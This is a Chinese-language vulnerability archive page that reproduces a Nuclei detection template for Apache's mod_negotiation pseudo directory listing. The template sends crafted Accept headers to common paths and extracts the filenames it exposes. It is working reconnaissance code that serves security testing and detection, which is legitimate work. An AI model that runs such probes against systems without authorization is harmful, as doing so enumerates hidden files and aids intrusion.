---
title: 'apache-mod-negotiation-listing: Apache mod_negotiation - Pseudo Directory Listing'
cve: ''
severity: 低危
type: ''
vendor: apache
product: apache-mod-negotiation
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-mod-negotiation-listing.yaml
biupoc_url: https://poc.biu.life/ti/SB6H1p3UPiLN58ZV3BFrbZyTKDlKbECEugx2jd6KEIrT1YFJAO2q8hQo13XhCykj9zuCM9HWbTieqiM2hvVFdEMZKIoSOfXIU2MjCDxne24jMx8egZ1u
references:
- https://pentest-tools.com/vulnerabilities-exploits/apache-mod-negotiation-pseudo-directory-listing_28427
- https://hackerone.com/reports/475167
- https://httpd.apache.org/docs/current/mod/mod_negotiation.html
- https://www.acunetix.com/vulnerabilities/web/apache-mod_negotiation-filename-bruteforcing/
- https://www.tenable.com/plugins/was/113165
- https://securityhorror.blogspot.com/2015/02/apache-modnegotiation-filename.html
- https://s4e.io/tools/apache-mod-negotiation-pseudo-directory-listing-detection-scanner
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/mod_negotiation_brute/
- https://www.ush.it/2008/07/02/mod_negotiation-directory-listing-filename-bruteforcing/
- https://bugzilla.mozilla.org/show_bug.cgi?id=783125
---

# apache-mod-negotiation-listing: Apache mod_negotiation - Pseudo Directory Listing

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SB6H1p3UPiLN58ZV3BFrbZyTKDlKbECEugx2jd6KEIrT1YFJAO2q8hQo13XhCykj9zuCM9HWbTieqiM2hvVFdEMZKIoSOfXIU2MjCDxne24jMx8egZ1u) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：apache-mod-negotiation
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected Apache server with mod_negotiation and MultiViews enabled, exposing a pseudo directory listing when invalid Accept headers are sent to extensionless filenames.

## PoC

```yaml
id: apache-mod-negotiation-listing

info:
  name: Apache mod_negotiation - Pseudo Directory Listing
  author: 0x_Akoko
  severity: low
  description: |
    Detected Apache server with mod_negotiation and MultiViews enabled, exposing a pseudo directory listing when invalid Accept headers are sent to extensionless filenames.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/apache-mod_negotiation-filename-bruteforcing/
    - https://cwe.mitre.org/data/definitions/538.html
  classification:
    cwe-id: CWE-538
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
  metadata:
    verified: true
    max-request: 5
  tags: apache,misconfig,exposure,mod-negotiation,vuln

http:
  - raw:
      - |
        GET {{path}} HTTP/1.1
        Host: {{Hostname}}
        Accept: fake/fake

    payloads:
      path:
        - /index
        - /test
        - /admin
        - /login
        - /config

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Available variants"
          - "href="
        condition: and

      - type: status
        status:
          - 406

      - type: word
        part: header
        words:
          - "text/html"

    extractors:
      - type: regex
        name: exposed_files
        part: body
        regex:
          - '<a href="([^"]+)">'
        group: 1
# digest: 4a0a00473045022100cc3ca39c3e7ecee6029c5667237d11ab706ae5fa18407a30133df8fcd904702a022061b928bb8e086fc220c2423104b21433a0c8dfb78baf0b89cfb00fe66f0952cf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-mod-negotiation-listing-apache-mod-negotiation-pseudo-directory-listing.yaml`](../../pocs/2026/2026_apache-mod-negotiation-listing-apache-mod-negotiation-pseudo-directory-listing.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-mod-negotiation-listing.yaml
- https://pentest-tools.com/vulnerabilities-exploits/apache-mod-negotiation-pseudo-directory-listing_28427
- https://hackerone.com/reports/475167
- https://httpd.apache.org/docs/current/mod/mod_negotiation.html
- https://www.acunetix.com/vulnerabilities/web/apache-mod_negotiation-filename-bruteforcing/
- https://www.tenable.com/plugins/was/113165
- https://securityhorror.blogspot.com/2015/02/apache-modnegotiation-filename.html
- https://s4e.io/tools/apache-mod-negotiation-pseudo-directory-listing-detection-scanner
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/mod_negotiation_brute/
- https://www.ush.it/2008/07/02/mod_negotiation-directory-listing-filename-bruteforcing/
- https://bugzilla.mozilla.org/show_bug.cgi?id=783125
